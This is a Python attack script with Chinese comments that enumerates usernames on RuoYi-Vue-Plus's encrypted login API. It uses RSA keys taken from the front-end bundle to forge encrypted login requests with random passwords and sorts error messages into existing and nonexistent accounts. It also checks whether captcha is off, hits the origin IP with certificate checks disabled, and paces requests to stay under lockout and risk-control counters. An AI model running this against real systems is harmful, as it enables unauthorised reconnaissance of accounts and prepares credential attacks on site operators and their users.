#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# RuoYi-Vue-Plus 加密登录接口用户名枚举（只读，不试口令）
# 依赖: pip install pycryptodome
import sys, json, base64, secrets, ssl, argparse, time
import urllib.request, urllib.error
from Crypto.PublicKey import RSA
from Crypto.Cipher import PKCS1_v1_5 as CK, AES
from Crypto.Util.Padding import pad, unpad

UA = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 '
      '(KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36')

def aes_key():
    return secrets.token_hex(16)          # 32 ascii chars，对齐前端 WB()

def enc_body(obj, key):
    data = json.dumps(obj, separators=(',', ':')).encode()
    return base64.b64encode(
        AES.new(key.encode(), AES.MODE_ECB).encrypt(pad(data, 16))
    ).decode()

def make_client(ip, host, pub_b64, priv_b64, clientid):
    pub = RSA.import_key(base64.b64decode(pub_b64))
    priv = RSA.import_key(base64.b64decode(priv_b64)) if priv_b64 else None

    def decrypt_resp(body, hdr_key):
        if not hdr_key or not priv:
            return body
        try:
            k = CK.new(priv).decrypt(base64.b64decode(hdr_key), None)
            key = base64.b64decode(k).decode()
            return unpad(AES.new(key.encode(), AES.MODE_ECB).decrypt(
                base64.b64decode(body)), 16).decode()
        except Exception as e:
            return '[decrypt-failed:%s] %s' % (e, body[:200])

    def post(path, obj):
        key = aes_key()
        payload = enc_body(obj, key).encode()
        hdrs = {
            'Host': host,
            'Content-Type': 'application/json;charset=utf-8',
            'clientid': clientid,
            'encrypt-key': base64.b64encode(
                CK.new(pub).encrypt(base64.b64encode(key.encode()).decode())).decode(),
            'User-Agent': UA,
            'Accept': 'application/json, text/plain, */*',
        }
        req = urllib.request.Request('https://%s%s' % (ip, path), data=payload,
                                     headers=hdrs, method='POST')
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        try:
            r = urllib.request.urlopen(req, timeout=25, context=ctx)
            code, h, raw = r.status, dict(r.headers), r.read().decode('utf-8', 'replace')
        except urllib.error.HTTPError as e:
            code, h, raw = e.code, dict(e.headers), e.read().decode('utf-8', 'replace')
        return code, decrypt_resp(raw, h.get('encrypt-key') or h.get('Encrypt-Key'))

    return post

def probe_captcha(ip, host):
    """GET /prod-api/auth/code —— captchaEnabled=false 表示登录无图形码"""
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    req = urllib.request.Request('https://%s/prod-api/auth/code' % ip,
                                 headers={'Host': host, 'User-Agent': UA,
                                          'Accept': 'application/json'})
    try:
        r = urllib.request.urlopen(req, timeout=20, context=ctx)
        return r.status, r.read().decode('utf-8', 'replace')
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode('utf-8', 'replace')

def classify(msg):
    if 'does not exist' in msg:            return 'NOT_EXIST'
    if 'Password input error' in msg:      return 'EXISTS'
    if '没有访问权限' in msg:               return 'ENC_GUARD'
    if 'clientid' in msg.lower():          return 'NO_CLIENTID'
    return 'OTHER'

def main():
    p = argparse.ArgumentParser()
    p.add_argument('--ip', required=True, help='源站 IP，如 43.134.75.172')
    p.add_argument('--host', required=True, help='vhost，如 bk.example.com')
    p.add_argument('--pub', required=True, help='bundle 中 setPublicKey 的 RSA 公钥 b64')
    p.add_argument('--priv', default='', help='bundle 中 setPrivateKey 的私钥 b64（解响应用）')
    p.add_argument('--clientid', default='e5cd7e4891bf95d1d19206ce24a7b32e')
    p.add_argument('--users', default='admin', help='逗号分隔候选账号，建议不超过 6 个')
    p.add_argument('--delay', type=float, default=2.0)
    a = p.parse_args()

    c, body = probe_captcha(a.ip, a.host)
    print('[captcha] HTTP %s %s' % (c, body[:200]))
    if c == 200 and '"captchaEnabled":false' in body:
        print('[captcha] 验证码关闭 —— 登录无需图形码（仍受失败计数限制）')

    post = make_client(a.ip, a.host, a.pub, a.priv, a.clientid)
    for u in [x.strip() for x in a.users.split(',') if x.strip()]:
        obj = {'username': u, 'password': 'Zz_' + secrets.token_hex(4) + '!9',
               'code': '', 'uuid': '', 'clientId': a.clientid,
               'grantType': 'password', 'rememberMe': False}
        code, dec = post('/prod-api/auth/login', obj)
        print('[login] %-20s HTTP %s -> %s :: %s' % (u, code, classify(dec), dec[:180]))
        time.sleep(a.delay)   # 控速，避免触发 5 次计数与风控

if __name__ == '__main__':
    main()